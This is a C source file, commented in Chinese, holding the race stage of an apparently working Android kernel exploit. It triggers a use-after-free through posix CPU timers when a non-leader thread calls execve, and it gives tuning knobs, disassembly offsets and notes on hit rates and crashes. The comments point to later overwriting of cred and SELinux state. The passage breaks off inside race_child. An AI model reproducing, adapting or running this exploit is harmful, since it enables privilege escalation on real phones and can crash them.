/*
 * race.c -- 非 leader 线程 execve 竞态（stage C）
 *
 * 移植自 GhostKey app/src/main/cpp/uaf_plant.c（同 6.6.118-android15-8 KMI），
 * 保留本工程已验证的泄漏层（leak.c）作为取址手段。
 *
 * ###############################################################
 * #  危险：本文件会真的触发内核 UAF。失败最常见的结果是 panic ->  #
 * #        立刻重启。不会变砖，但请确保手机里没有未同步数据。      #
 * ###############################################################
 *
 *
 * 真实机制（CNA 原文 + 参考实现共同确认）
 * --------------------------------------
 * 非 leader 线程调用 execve() 时：
 *
 *   de_thread()
 *     └─ 杀掉其它线程，并把它们从 timerqueue 摘除
 *        但 timer_lock_sighand() 用【旧 TID】查 task 会失败，
 *        于是误以为 CPU timer node 已经出队（实际没有）
 *   begin_new_exec()
 *     └─ exit_itimers()        <- 释放那些仍挂在 rbtree 上的 k_itimer
 *   ...
 *   wait4() / release_task()
 *     └─ posix_cpu_timers_exit() -> timerqueue_del() -> rb_erase()
 *                                  ^^^^ 对已释放对象操作 = UAF 写
 *
 * 所以 UAF 发生在【回收僵尸】阶段，不在 execve 过程中。
 * 这也解释了为什么只在 execve 路径挂探针看不到任何异常。
 *
 *
 * 三个必要条件（缺一不可）
 * ----------------------
 *   1. timer 必须由【执行 execve 的那个线程】自己创建
 *      -> it.cpu.task 指向它，lock_task_sighand 才会走失败分支
 *      -> 因此必须用 CLOCK_THREAD_CPUTIME_ID
 *   2. 必须有一个辅助线程持续持有 mmap_lock（mprotect 扫海量 VMA）
 *      -> 拉宽窗口，让 de_thread 与 execve 的交错持续足够久
 *   3. 必须用 waitid(WNOWAIT) 先看到僵尸、把伪造的页铺好，
 *      再 waitpid() 触发 release_task —— 顺序反了就白跑
 */

#include "miro.h"

#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/wait.h>

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif
#ifndef MAP_STACK
#define MAP_STACK 0
#endif

/* ------------------------------------------------------------------ 参数 */

/*
 * 参数。
 *
 * 【不要随意加大】xring 适配记录 §16 记录了同一个坑：
 * locker 的父进程被 killer SIGKILL 后会 reparent 到 init，
 * 若 locker 不知道要退，就会一直抱着 VMA 做 mprotect；
 * 多轮叠加（他们实测看到 18 个）就是整机重启的直接原因。
 *
 * 所以保持参考实现的 3 个 locker / 30000 VMA，
 * 并配合 killer_fn 里的 g_stop = 1 一起使用。
 */
#define RACE_NVMA        30000          /* VMA 数量（< vm.max_map_count 65530） */
#define RACE_HELPER_STK  (1 << 20)
#define RACE_NLOCKERS    3
#define RACE_MAXHELPERS  8
#define RACE_LOG_N       8              /* 每个 locker 记录多少轮持锁时长 */

/*
 * ------------------------------------------------------------------ 可调参数
 *
 * 【为什么必须可调】
 * 这条链纯靠时序，而时序取决于：CPU 数量与频率、调度器、热节流、
 * 内存压力。换机型/换 CPU 体质就要重新对。硬编码 = 一旦不适配就 0%。
 *
 * 全部经命令行 --tune 类参数覆盖，默认值 = 曾经跑成功过的那一版。
 */
static int g_nlockers = RACE_NLOCKERS;
static int g_nvma = RACE_NVMA;
static int g_ntimers = MIRO_NTIMERS;
static int g_killer_yield;      /* 1 = ESRCH 轮询里 sched_yield() */
static int g_killer_orphan_every = 4096;  /* 每 N 轮才查一次孤儿 */
static long g_exec_delay_us;    /* locker 持锁确认后到 execve 的额外等待 */

/*
 * locker 绑核策略。
 *
 * 0 = 继承子进程的亲和性（全部在 cpu1 上排队）——【默认，安全】
 * 1 = 铺开到 cpu2..cpuN——【危险，已实测导致整机死机】
 *
 * ###############################################################
 * #  警告：不要打开这个                                           #
 * #                                                             #
 * #  铺开后 N 个核会同时跑 120MB 的 mprotect 循环，全在争同一个  #
 * #  mmap_lock。实测 --lockers 6 加铺核会直接死机（watchdog）。    #
 * #                                                             #
 * #  xring §16 也记了同一个坑：locker 叠多 = 整机重启。           #
 * #  本项保留只为回退排查，默认必须为 0。                         #
 * ###############################################################
 */
static int g_locker_pin = 0;

/*
 * ###############################################################
 * #  【校准专用：不武装 victim timer】                            #
 * #                                                             #
 * #  为什么这个开关是“零风险”的关键：                           #
 * #                                                             #
 * #  只有 timer_settime() 过的时间节点会被 timerqueue_add()      #
 * #  插进 rbtree。只 timer_create(SIGEV_NONE) 的 timer 从来      #
 * #  不在树里。                                                  #
 * #                                                             #
 * #  旧版 calib 把 victim timer 武了，于是：                     #
 * #    exec_mmap 返回 -EINTR（窗口打开）                        #
 * #      -> begin_new_exec 提前返回，0x506c 的                  #
 * #         posix_cpu_timers_exit 没执行                        #
 * #      -> 节点留在树里                                        #
 * #      -> do_exit 里的 exit_itimers 把 timer 释放了            #
 * #      -> release_task 里的 posix_cpu_timers_exit            #
 * #         对已释放内存做 rb_erase()                          #
 * #      -> 但 calib 不铺页！内存里是 slab 空闲链指针，          #
 * #         rb_erase 拿着它当 parent/left/right 去回溯与旋转    #
 * #      -> 写到任意内核地址 -> panic / 死机                     #
 * #                                                             #
 * #  所以“零风险校准”跑的是和真利用【完全一样】的 UAF，          #
 * #  只是少了铺页那一步。命中率越高，砸中未初始化内存的概率越大。  #
 * #                                                             #
 * #  关掉武装以后，节点从未入树：                                #
 * #    posix_cpu_timers_exit 第一条指令 ldr x20,[x0,#0x788]     #
 * #    -> 树空 -> cbz 直接返回 -> timerqueue_del 一次不调        #
 * #  结构上不可能出现悬挂节点，也就不可能 rb_erase 写垃圾。      #
 * #                                                             #
 * #  代价：不再能直接数 del(head!=0)。但窗口判据仍然完整 ——     #
 * #  exec_mmap 返回负值这一件事本身就等价于“若武装则必然留悬挂”， #
 * #  因为它跳过的正是清树的那 16 条指令。                        #
 * ###############################################################
 */
static int g_no_arm;

void race_set_no_arm(int on)
{
	g_no_arm = on ? 1 : 0;
}

int race_no_arm(void)
{
	return g_no_arm;
}

/* locker 数量。
 *
 * 【硬上限 4，强建议保持 3】
 * 每个 locker 都要做一次 ~120MB 的 mprotect。实测：
 *   3 个 = 可用（当前默认）
 *   6 个 = 直接死机（配合铺核更秒）
 * 这不是“重试就能好”的调参，是会重启手机的。
 */
void race_set_lockers(int n)
{
	if (n >= 1 && n <= 4)
		g_nlockers = n;
	else if (n > 4)
		ERR("race_set_lockers(%d) 拒绝：>4 会死机，保持 ≤4", n);
}

void race_set_nvma(int n)
{
	/*
	 * 【硬上限 40000，强建议保持 30000】
	 * VMA 数 × locker 数 × mprotect 频率 = 整机内存/锁压力。
	 * 50000 加 6 个 locker 已验证会死机。
	 */
	if (n >= 100 && n <= 40000)
		g_nvma = n;
	else if (n > 40000)
		ERR("race_set_nvma(%d) 拒绝：>40000 风险过高，保持 ≤40000", n);
}

void race_set_ntimers(int n)
{
	if (n >= 64 && n <= 8192)
		g_ntimers = n;
}

int race_ntimers(void)
{
	return g_ntimers;
}

/* 当前配置的 locker / VMA 数量（供 calib 汇总打印） */
int race_lockers_cfg(void)
{
	return g_nlockers;
}

int race_nvma_cfg(void)
{
	return g_nvma;
}

/* victim 取中间那个，与参考实现一致 */
int race_victim_index(void)
{
	return g_ntimers / 2;
}

void race_set_killer_yield(int on)
{
	g_killer_yield = on ? 1 : 0;
}

void race_set_exec_delay_us(long us)
{
	g_exec_delay_us = (us >= 0 && us <= 200000) ? us : 0;
}

void race_set_locker_pin(int on)
{
	g_locker_pin = on ? 1 : 0;
}

/* ------------------------------------------------------------------ 共享状态 */

struct race_ipc {
	int phase;
	int helpers[RACE_MAXHELPERS];
	int nhelpers;
	int lockers;	/* 已进入 mprotect 循环的 locker 数（写在共享页，父进程可读） */
};

static struct race_ipc *volatile ipc;
static void *g_vmas;
static size_t g_vmalen;

static volatile int g_go;
static volatile int g_stop;
static volatile int g_lockers;
static volatile int g_in_mprotect;
static volatile int g_exec_tid;
static volatile int g_arm;
static volatile long long g_locker_us[RACE_NLOCKERS][RACE_LOG_N];
static volatile int g_locker_n[RACE_NLOCKERS];

/*
 * ------------------------------------------------------------------ helper 追踪
 *
 * ###############################################################
 * #  为什么必须有这个                                              #
 * #                                                             #
 * #  race_stop_helpers() 只等 50 x 10ms = 500ms。但一个 locker   #
 * #  正在做 120MB 的 mprotect（实测单次可达 720ms），SIGKILL 只是  #
 * #  挂起，它要等这次 mprotect 做完才真正退出。                    #
 * #                                                             #
 * #  于是：第1轮漏 1 个、第2轮漏 1 个 …… --attempts 24 就能叠十几个 #
 * #  locker 同时在跑 120MB mprotect → 整机内存/锁压 → watchdog 死机。#
 * #                                                             #
 * #  实测：attempts=3 能跑，attempts=24 必死，lockers=6 秒死。      #
 * #                                                             #
 * #  所以：跨轮记下所有 helper pid，每轮开始前先扫一遍。            #
 * #  上一个没死干净就不开新一轮——宁可不跑，不可叠负载。            #
 * ###############################################################
 */
#define RACE_MAX_TRACKED 256
static pid_t g_tracked[RACE_MAX_TRACKED];
static int g_ntracked;

/*
 * 这个 pid 现在是不是【我们自己的】 helper？
 *
 * ###############################################################
 * #  为什么必须查 comm（严重 bug 修正）                          #
 * #                                                             #
 * #  g_tracked 里存的是历史 helper 的 pid。被回收后，内核会     #
 * #  把这些 pid 重新分配给别的进程（其中包括 adbd、logd 等）。   #
 * #                                                             #
 * #  旧代码只做 kill(pid,0)：                                                                #
 * #    - 成功（说明有进程占着这个 pid）→ 当成“残留 helper”    #
 * #      → 发 SIGKILL 杀掉那个【无关进程】，还白等 3 秒。        #
 * #                                                             #
 * #  后果（全都被实测到）：                                       #
 * #    - 误杀系统进程 → adb shell 断开 / 系统异常              #
 * #    - 每轮假阳性 → 每轮都 return -1 跳过 → 成功率归零       #
 * #    - 3 秒×N 吃光预算 → 看起来“什么都做不了”                 #
 * #                                                             #
 * #  所以：kill 前必须先 /proc/<pid>/comm 确认是我们的进程。     #
 * ###############################################################
 */
static int pid_is_ours(pid_t p)
{
	char path[64], buf[64];
	FILE *f;
	int ours = 0;

	snprintf(path, sizeof(path), "/proc/%d/comm", (int)p);
	f = fopen(path, "r");
	if (!f)
		return 0;	/* 进程已不存在 */
	if (fgets(buf, sizeof(buf), f)) {
		buf[strcspn(buf, "\r\n")] = '\0';
		if (!strncmp(buf, "khrkill", 7) ||
		    !strncmp(buf, "khleak", 6) ||
		    !strncmp(buf, "khl-", 4))
			ours = 1;
	}
	fclose(f);
	return ours;
}

static void track_helper(pid_t p)
{
	if (p <= 0)
		return;
	for (int i = 0; i < g_ntracked; i++)
		if (g_tracked[i] == p)
			return;
	if (g_ntracked < RACE_MAX_TRACKED)
		g_tracked[g_ntracked++] = p;
}
static int pin_cpu_local(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

int race_cpu_count(void)
{
	return cpu_count();
}

/* 已经进入 mprotect 循环的 locker 数量（从共享页读，跨进程可见） */
int race_lockers(void)
{
	return ipc ? ipc->lockers : 0;
}

/* ------------------------------------------------------------------ VMA ballast */

/*
 * 铺一大堆 1 页的 VMA，供 locker 用 mprotect 反复扫。
 *
 * 每个 VMA 都映射同一个 memfd 页的前 4096 字节（MAP_SHARED），
 * 所以物理页只有一份 —— 目的是制造 VMA 数量，不是占内存。
 * PROT_NONE 先留空，locker 会在 PROT_NONE / PROT_READ 之间切换。
 */
static int prepare_vmas(void)
{
	int fd;
	void *base;
	long page = 4096;

	fd = (int)syscall(SYS_memfd_create, "v", MFD_CLOEXEC);
	if (fd < 0 || ftruncate(fd, page))
		return -1;

	g_vmalen = (size_t)g_nvma * (size_t)page;
	base = mmap(NULL, g_vmalen, PROT_NONE,
		    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (base == MAP_FAILED)
		return -1;

	for (int i = 0; i < g_nvma; i++) {
		void *at = (char *)base + (size_t)i * (size_t)page;

		if (mmap(at, (size_t)page, PROT_READ,
			 MAP_SHARED | MAP_FIXED, fd, 0) != at) {
			close(fd);
			return -1;
		}
	}
	close(fd);
	g_vmas = base;
	return 0;
}

/* ------------------------------------------------------------------ helpers */

static int spawn_helper(int (*fn)(void *), void *arg)
{
	void *stack = mmap(NULL, RACE_HELPER_STK, PROT_READ | PROT_WRITE,
			   MAP_PRIVATE | MAP_ANONYMOUS | MAP_STACK, -1, 0);

	if (stack == MAP_FAILED)
		return -1;
	return clone(fn, (char *)stack + RACE_HELPER_STK,
		     CLONE_VM | SIGCHLD, arg);
}

/*
 * locker：反复 mprotect 整片 VMA，持住 mmap_lock。
 *
 * 这是拉宽竞态窗口的主力。没有它，de_thread() 会安静地等到其它线程
 * 彻底退出才继续，execve 与 timer 释放之间就不存在交错。
 */
static int locker_fn(void *arg)
{
	int prot = PROT_NONE;
	int id = (int)(intptr_t)arg;
	unsigned long iter = 0;

	/*
	 * 【改名（不影响时序）】
	 *
	 * 这是 clone 出来的函数体的第一条语句，在 while (!g_go) 之前，
	 * 离 mprotect 临界区还很远，也不在 killer 的 ESRCH 轮询里。
	 * 单次 prctl，代价几个微秒，对持锁时长与竞态窗口零影响。
	 *
	 * 不改名的后果：locker 继承父进程 comm = "khleak"，
	 * 跟主程序同名，ps 里分不出哪个是残留、哪个是在跑的 khleak，
	 * 也无法安全地只杀残留而不误伤主进程。
	 */
	(void)prctl(PR_SET_NAME, "khl-locker", 0, 0, 0);

	/*
	 * 铺开到不同核：cpu2 起，避开 exec 线程（cpu0）与子进程主体（cpu1）。
	 * 失败不致命，退化为继承亲和性。
	 */
	if (g_locker_pin) {
		int nc = cpu_count();
		int cpu = 2 + (id % ((nc > 2) ? (nc - 2) : 1));

		if (cpu >= nc)
			cpu = nc - 1;
		(void)pin_cpu_local(cpu);
	}

	while (!g_go) {
		/*
		 * 只在等待阶段检查孤儿：那时还没持锁，syscall 代价无关紧要。
		 */
		if (g_stop || getppid() == 1)
			return 0;
		sched_yield();
	}
	g_lockers++;
	if (ipc)
		__sync_fetch_and_add(&ipc->lockers, 1);

	/*
	 * 【硬约束：持锁循环里不允许任何日志 / 系统调用】
	 *
	 * 这里曾经写 LOG("[locker] iter=... ")，而 LOG 走 stderr -> adb
	 * 管道，每次阻塞可达毫秒级。更致命的是它就在 g_in_mprotect = 0
	 * 之后，也就是【锁空闲】的那一刻。
	 *
	 * 实测：把 iter==1 改成 iter<=6 后，成功率从 50% 直接掉到 0。
	 *
	 * 所以：计时只写共享内存（CLONE_VM，无 syscall），
	 * 由父进程在开奖后统一打印。
	 */
	while (!g_stop) {
		struct timespec a, b;
		long long us;

		g_in_mprotect = 1;
		clock_gettime(CLOCK_MONOTONIC, &a);
		(void)mprotect(g_vmas, g_vmalen, prot);
		clock_gettime(CLOCK_MONOTONIC, &b);

		us = (b.tv_sec - a.tv_sec) * 1000000LL +
		     (b.tv_nsec - a.tv_nsec) / 1000LL;
		g_in_mprotect = 0;

		if (id >= 0 && id < RACE_NLOCKERS && iter < RACE_LOG_N) {
			g_locker_us[id][iter] = us;
			if (g_locker_n[id] < (int)iter + 1)
				g_locker_n[id] = (int)iter + 1;
		}
		iter++;

		/* 每 64 轮才查一次孤儿（避免每轮一次 getppid syscall） */
		if ((iter & 63) == 0 && getppid() == 1)
			return 0;

		prot = (prot == PROT_NONE) ? PROT_READ : PROT_NONE;
	}
	return 0;
}

/* 父进程在开奖后统一打印 locker 的持锁时长走势 */
void race_dump_locker_timings(void)
{
	for (int i = 0; i < RACE_NLOCKERS; i++) {
		if (g_locker_n[i] <= 0)
			continue;
		LOG("[locker%d] 持锁时长:", i);
		for (int k = 0; k < g_locker_n[i] && k < RACE_LOG_N; k++)
			LOG("   iter=%d  %lld us", k + 1, g_locker_us[i][k]);
	}
}

/*
 * killer：等 exec 线程的旧 TID 消失后，立刻 SIGKILL 整个线程组。
 *
 * tgkill(tgid, old, 0) 只是"探活"：de_thread() 把非 leader 线程杀掉后
 * 这个 TID 就不存在了，返回 ESRCH —— 那一瞬间就是 exit_itimers() 已经
 * 释放了 timer、但进程还没被回收的最佳时机。
 *
 * 【两个必须照参考实现写的细节】
 *
 * 1. 循环体纯自旋，不能 sched_yield。
 *    同 CPU 上还跑着 3 个 mprotect locker，一让出 CPU 就是毫秒级，
 *    窗口直接错过。GhostKey uaf_plant.c 与 xring xr98260p_race.c
 *    的该循环都没有任何 yield。
 *
 * 2. 先发 SIGKILL，后打日志。
 *    日志走 adb 管道，可能阻塞几十微秒到几毫秒；插在 ESRCH 与
 *    SIGKILL 之间，exec 线程早就 execve 完、_exit(0) 了，
 *    外层就会看到 status=0 而不是预期的 status=9。
 *    （实测就是因此连续 16 轮全 status=0）
 *
 * 3. 【绝对不能在 SIGKILL 后置 g_stop】
 *    这里有一个真实的两难，必须说清楚：
 *
 *    xring 适配记录 §16 加了 `g_stop = 1`，目的是修“locker 被 reparent
 *    到 init 后永久 mprotect”导致的整机重启。
 *    但 killer 是在 de_thread 结束（ESRCH）那一瞬间置位的，
 *    而 exec_mmap 就在 de_thread 之后几十条指令处。
 *
 *    置 g_stop => locker 立即停止 mprotect => mmap_lock 空出来
 *              => exec_mmap 的 mutex_lock_killable 快路径（纯 CAS，
 *                 不检查信号）直接成功 => ret=0
 *              => 0x506c 的 posix_cpu_timers_exit 执行，树被清空
 *              => 不可能有 UAF
 *
 *    实测证据：delcount 打出 `exec_mmap: 返回负值 0 次`，
 *    同时 `del(head!=0)=0`，完全是这个因果链。
 *
 *    所以 3 号做法改成：不置 g_stop，靠下面两条防残留——
 *      (a) locker_fn 里的 getppid()==1 检查（父进程死后自己退）
 *      (b) race_stop_helpers()：父进程 waitpid 后 SIGKILL + 轮询确认消失
 *    （b）不依赖子进程存活，所以不会出现 xring 那个永久残留。
 */
static int killer_fn(void *arg)
{
	int tgid = (int)(intptr_t)arg;
	int old;

	(void)prctl(PR_SET_NAME, "khrkill", 0, 0, 0);

	while (!(old = g_exec_tid)) {
		if (g_stop || getppid() == 1)
			return 0;
		sched_yield();
	}

	/*
	 * 【ESRCH 轮询循环：只允许一次 syscall】
	 *
	 * 这里是检测“旧 TID 消失”的全部机制，而那一刻到 exec_mmap 只有
	 * 微秒级。曾经在这里加过 getppid() 检查孤儿，等于每轮多一次
	 * syscall，检测延迟翻倍——成功率从 ~50% 直接掉到 0。
	 *
	 * 现在：孤儿检查改成每 N 轮一次（纯计数器，无 syscall）。
	 * 注意也不能无谓地 sched_yield（默认关，用 --killer-yield 开）。
	 */
	{
		long spin = 0;

		for (;;) {
			if (syscall(SYS_tgkill, tgid, old, 0) < 0 &&
			    errno == ESRCH)
				break;
			if (g_killer_yield)
				(void)sched_yield();
			if (++spin >= g_killer_orphan_every) {
				spin = 0;
				if (g_stop || getppid() == 1)
					return 0;
			}
		}
	}

	/* 看到 ESRCH 后立即补发，直到目标真的消失 */
	{
		long sent = 0;

		for (;;) {
			if (syscall(SYS_tgkill, tgid, tgid, SIGKILL) < 0 &&
			    errno == ESRCH)
				break;
			sent++;
			if (sent > 8192)
				break;
		}
		LOG("[killer] tgid=%d old=%d 补发 %ld 次", tgid, old, sent);
	}
	return 0;
}

/* ------------------------------------------------------------------ exec 线程 */

static const char *g_self_path;
static volatile int g_timers_ready;

/*
 * 1 = 独立的 timer 线程创建 timer（默认，符合 CNA 语义）
 * 0 = exec 线程自己创建（GhostKey 原结构，作为对照）
 *
 * 为什么默认必须用另一个线程：
 *   posix_cpu_timer_del() 里
 *
 *       sighand = lock_task_sighand(p, &flags);   // p = ctmr->task
 *       if (unlikely(sighand == NULL))
 *               return 0;                          // 不摘树，直接返回
 *       timerqueue_del(ctmr->head, &ctmr->node);
 *
 *   lock_task_sighand 只在 p->sighand == NULL 时失败，
 *   而 sighand 只在【另一个任务的】__exit_signal() 里被置 NULL。
 *
 *   current 在跑 exit_itimers() 时自己的 sighand 绝不是 NULL，
 *   所以 ctmr->task == current 时必然成功、必然正常摘树，
 *   不可能产生 UAF。
 *
 *   => timer 必须由另一个会被 de_thread 杀掉的线程创建。
 */
static int g_creator_other = 0;

/*
 * ⚠ 本机（miro 6.6.118）实测结论与早期注释相反，以数据为准：
 *
 *   creator = exec（g_creator_other = 0，exec 线程自己建 timer）
 *       → 能出 del(head!=0)=1，comm / selinux / cred 都靠这个成功
 *   creator = other（g_creator_other = 1，独立 timer 线程）
 *       → 实测连续 5 轮 del(head!=0)=0，命中率 0%
 *
 * 早期注释里“timer 必须由另一个会被 de_thread 杀掉的线程创建”
 * 在当前内核上没有成立。具体原因待查，但既然 exec 路径能稳定出
 * del(head!=0)=1（即 rb_erase 真的打到了我们的假 node），
 * 就以它为准，不再押注理论推导。
 *
 * 所以默认值改成 0，与 `plant --target comm/selinux/cred` 完全一致。
 * 需要对照实验时用 --creator other 打开。
 */

/*
 * 用哪个时钟，这决定节点挂在哪棵树上 —— 是这条链成败的分水岭。
 *
 * vmlinux 反汇编（miro 6.6.118-gc44b714366cc）：
 *
 *   begin_new_exec:
 *     0x506c  bl posix_cpu_timers_exit       <- 清 tsk->posix_cputimers
 *     0x507c  bl exit_itimers                <- 才释放对象
 *     0x5080  bl flush_itimer_signals
 *     （没有 posix_cpu_timers_exit_group）
 *
 *   release_task（_exit_signal 内联）:
 *     0xb47d0  bl posix_cpu_timers_exit       <- tsk + 0x780
 *     0xb47dc  bl posix_cpu_timers_exit_group <- signal + 0x128
 *
 *   posix_cpu_timers_exit 第一条指令是
 *     ldr x20, [x0, #0x788]      ; x20 = tq.rb_leftmost
 *     cbz x20, ...               ; 树空则直接返回
 *
 * 结论：
 *   CLOCK_THREAD_CPUTIME_ID  -> 节点在 tsk->posix_cputimers，
 *       正好在 0x506c 被清掉，比 0x507c 的 exit_itimers 早 16 条指令。
 *       等真正释放时树已空，cbz 跳过，timerqueue_del 一次都不会调。
 *       => 实测 20+ 轮“HIT + status=9 + 不崩不写”的全部原因。
 *
 *   CLOCK_PROCESS_CPUTIME_ID -> 节点在 signal->posix_cputimers，
 *       begin_new_exec 不清这棵树；对象被 exit_itimers 释放后，
 *       要等到 release_task 里的 posix_cpu_timers_exit_group 才遍历。
 *
 *       【但实测 PROCESS 也是安全的】
 *       posix_cpu_timer_del 对 PROCESS 时钟用 pid_task(pid, PIDTYPE_TGID)
 *       （0x19c: bic w1, w9, w8, lsr #2，bit2=0 时 w1=1）。
 *       exchange_tids 之后 E 就是 leader，tgid 那个 pid 仍指向 E，
 *       pid_task 必然成功 -> lock_task_sighand 成功 -> 正常摘树。
 *       delcount 实测：del(head!=0)=1、tq(node==victim)=1 且在 eg 之前，
 *       即节点由 del 自己在 free 前摘掉 —— 没有悬挂节点。
 *
 *   => 唯一可能产生悬挂节点的是 CLOCK_THREAD_CPUTIME_ID：
 *      it.cpu.pid 是 E 的 tid pid，exchange_tids 后归老 leader，
 *      de_thread 里 release_task(leader) 把它 unhash，pid_task 返回 NULL。
 *      但这个条件只在【0x506c 没执行】时有意义，也就是 exec_mmap 必须失败。
 *      所以默认用 THREAD 时钟，并要求 locker 把 mmap_lock 挡住。
 */
#define RACE_CLOCK_PROCESS 0
#define RACE_CLOCK_THREAD  1

static int g_clock_kind = RACE_CLOCK_THREAD;

void race_set_clock(int kind)
{
	g_clock_kind = (kind == RACE_CLOCK_THREAD) ? RACE_CLOCK_THREAD
						  : RACE_CLOCK_PROCESS;
}

static inline clockid_t race_clock_id(void)
{
	return g_clock_kind == RACE_CLOCK_THREAD ? CLOCK_THREAD_CPUTIME_ID
						  : CLOCK_PROCESS_CPUTIME_ID;
}

void race_set_creator(int other)
{
	g_creator_other = other ? 1 : 0;
}

/*
 * timer 线程：创建 MIRO_NTIMERS 个 CLOCK_THREAD_CPUTIME_ID timer，
 * 第 MIRO_TIMER_INDEX 个用 SIGEV_SIGNAL + timer_settime 武装
 * （只有武装过的 timer 才会被 timerqueue_add 插进 rbtree）。
 *
 * 建完就 park，等 de_thread() 把它杀掉。
 * 必须 pin 在 cpu0：collect_nth 读的是 cpu0 的 raw trace。
 */
static void *timer_fn(void *arg)
{
	struct sigevent plain;
	struct sigevent armed_event;
	struct itimerspec spec;
	int made = 0;

	(void)arg;
	memset(&plain, 0, sizeof(plain));
	plain.sigev_notify = SIGEV_NONE;

	memset(&armed_event, 0, sizeof(armed_event));
	armed_event.sigev_notify = SIGEV_SIGNAL;
	armed_event.sigev_signo = SIGRTMIN;

	memset(&spec, 0, sizeof(spec));
	spec.it_value.tv_sec = 3600;

	if (pin_cpu_local(0))
		_exit(116);

	while (ipc->phase < 2) {
		if (g_stop)
			_exit(124);
		sched_yield();
	}

	for (int i = 0; i < g_ntimers; i++) {
		timer_t id;
		int arm_now = !g_no_arm && (i == race_victim_index());

		if (timer_create(race_clock_id(),
				 arm_now ? &armed_event : &plain, &id))
			break;
		if (arm_now) {
			if (timer_settime(id, 0, &spec, NULL))
				break;
		}
		made++;
	}
	if (made < g_ntimers)
		_exit(120);

	LOG("[timer_fn] created=%d armed_idx=%d clock=%s", made,
	    g_no_arm ? -1 : race_victim_index(),
	    g_clock_kind == RACE_CLOCK_THREAD ? "THREAD" : "PROCESS");
	g_timers_ready = 1;

	for (;;)
		pause();
	return NULL;
}

/*
 * exec 线程：非 leader，只负责 execve。
 *
 * 默认（g_creator_other=1）由 timer_fn 建 timer，它自己不建；
 * g_creator_other=0 时回退到 GhostKey 的原结构（自己建），供对照。
 */
static void *exec_fn(void *arg)
{
	struct sigevent event;
	struct sigevent armed_event;
	struct itimerspec spec;
	timer_t armed = 0;
	int made = 0;
	char *argv[] = { (char *)g_self_path, (char *)"--exec-ok", NULL };
	int cpu = (int)(intptr_t)arg;

	if (pin_cpu_local(cpu))
		_exit(116);

	/* 等父进程把 trace 打开 */
	while (ipc->phase < 2) {
		if (g_stop)
			_exit(124);
		sched_yield();
	}

	if (!g_creator_other) {
		/* 对照路径：exec 线程自己建 timer */
		memset(&event, 0, sizeof(event));
		event.sigev_notify = SIGEV_NONE;
		memset(&armed_event, 0, sizeof(armed_event));
		armed_event.sigev_notify = SIGEV_SIGNAL;
		armed_event.sigev_signo = SIGRTMIN;
		memset(&spec, 0, sizeof(spec));
		spec.it_value.tv_sec = 3600;

		for (int i = 0; i < g_ntimers; i++) {
			timer_t extra;
			int arm_now = !g_no_arm &&
				      (i == race_victim_index());

			if (timer_create(race_clock_id(),
					 arm_now ? &armed_event : &event,
					 &extra))
				_exit(120);
			if (arm_now) {
				armed = extra;
				if (timer_settime(armed, 0, &spec, NULL))
					_exit(120);
			}
			made++;
		}
		if (made < g_ntimers)
			_exit(120);
		g_timers_ready = 1;
	} else {
		/* timer 由独立线程创建，这里只等它建完 */
		for (long i = 0; i < 40000000 && !g_timers_ready; i++) {
			if (g_stop)
				_exit(121);
			sched_yield();
		}
		if (!g_timers_ready) {
			LOG("[exec_body] timer 线程未就绪");
			_exit(121);
		}
	}

	g_exec_tid = (int)syscall(SYS_gettid);
	ipc->phase = 3;

	/* 等父进程取完 victim 地址 */
	while (ipc->phase < 4) {
		if (g_stop)
			_exit(125);
		sched_yield();
	}

	g_go = 1;
	/*
	 * 等 locker 真正拿住 mmap_lock。参考实现是无界等待 + g_stop 检查；
	 * 这里给一个很大的上界防死等，但上界要足够宽（locker 可能要
	 * 做一次 120MB 的 mprotect 才能置位 g_in_mprotect）。
	 */
	for (long i = 0; i < 2000000 && !g_in_mprotect; i++) {
		if (g_stop)
			_exit(123);
		sched_yield();
	}
	if (!g_in_mprotect) {
		LOG("[exec_body] locker 未持锁，放弃本轮");
		_exit(123);
	}

	/*
	 * 可选微调：持锁确认后的额外等待（--exec-delay-us）。
	 * 默认 0。万一本机 CPU 太快、execve 总落在 locker 放锁之后，
	 * 可以试负数以外的组合；或者调大 locker 数。
	 */
	if (g_exec_delay_us > 0) {
		struct timespec d = { .tv_sec = 0,
				      .tv_nsec = g_exec_delay_us * 1000L };

		nanosleep(&d, NULL);
	}

	/*
	 * 【绝对不能在这里写日志】
	 *
	 * 曾经这里有一行 LOG("[exec_body] begin tid=...")。
	 * 它走 stderr -> adb 管道，耗时可达毫秒级，而这一段到 execve
	 * 之间就是整个竞态窗口。实测 rs=0（exec_mmap 总走 CAS 快路径）
	 * 就是这个日志把 lockers 的持锁时间拖过去了。
	 *
	 * 只在 execve 失败后才允许写日志（见下面）。
	 */
	execve("/proc/self/exe", argv, NULL);
	LOG("[exec_body] execve failed errno=%d tid=%ld", errno,
	    (long)syscall(SYS_gettid));
	_exit(122);
	return NULL;
}

/* ------------------------------------------------------------------ 子进程 */

/*
 * 竞态子进程。
 *
 * 注意 child_race 是 _exit 结束的：整个过程由父进程用 SIGKILL 收场。
 */
void race_child(void)
{
	pthread_t exec_thread;
	pthread_t timer_thread;
	sigset_t block;
	int tgid = (int)getpid();

	sigemptyset(&block);
	sigaddset(&block, SIGRTMIN);
	sigprocmask(SIG_BLOCK, &block, NULL);

	if (prepare_vmas())
		_exit(110);

	/* exec 线程在 cpu0，子进程主体在 cpu1：让两者真正并行 */
	if (pin_cpu_local(1))
		_exit(115);

	for (int i = 0; i < g_nlockers; i++) {
		int pid = spawn_helper(locker_fn, (void *)(intptr_t)i);

		if (pid < 0)
			_exit(111);
		track_helper(pid);
		ipc->helpers[ipc->nhelpers++] = pid;
	}
	{
		int pid = spawn_helper(killer_fn, (void *)(intptr_t)tgid);

		if (pid < 0)
			_exit(112);
		track_helper(pid);
		ipc->helpers[ipc->nhelpers++] = pid;
	}

	/*
	 * timer 线程必须比 exec 线程先建，而且必须是一个【独立的、
	 * 会被 de_thread() 杀掉的非 leader 线程】。
	 * 这样 ctmr->task 指向它，而它在 __exit_signal 里先被置
	 * sighand=NULL，使得 exit_itimers 里的 lock_task_sighand 失败，
	 * 从而跳过 timerqueue_del —— 这才是 UAF 的前半段。
	 */
	if (g_creator_other) {
		if (pthread_create(&timer_thread, NULL, timer_fn, NULL))
			_exit(117);
	}

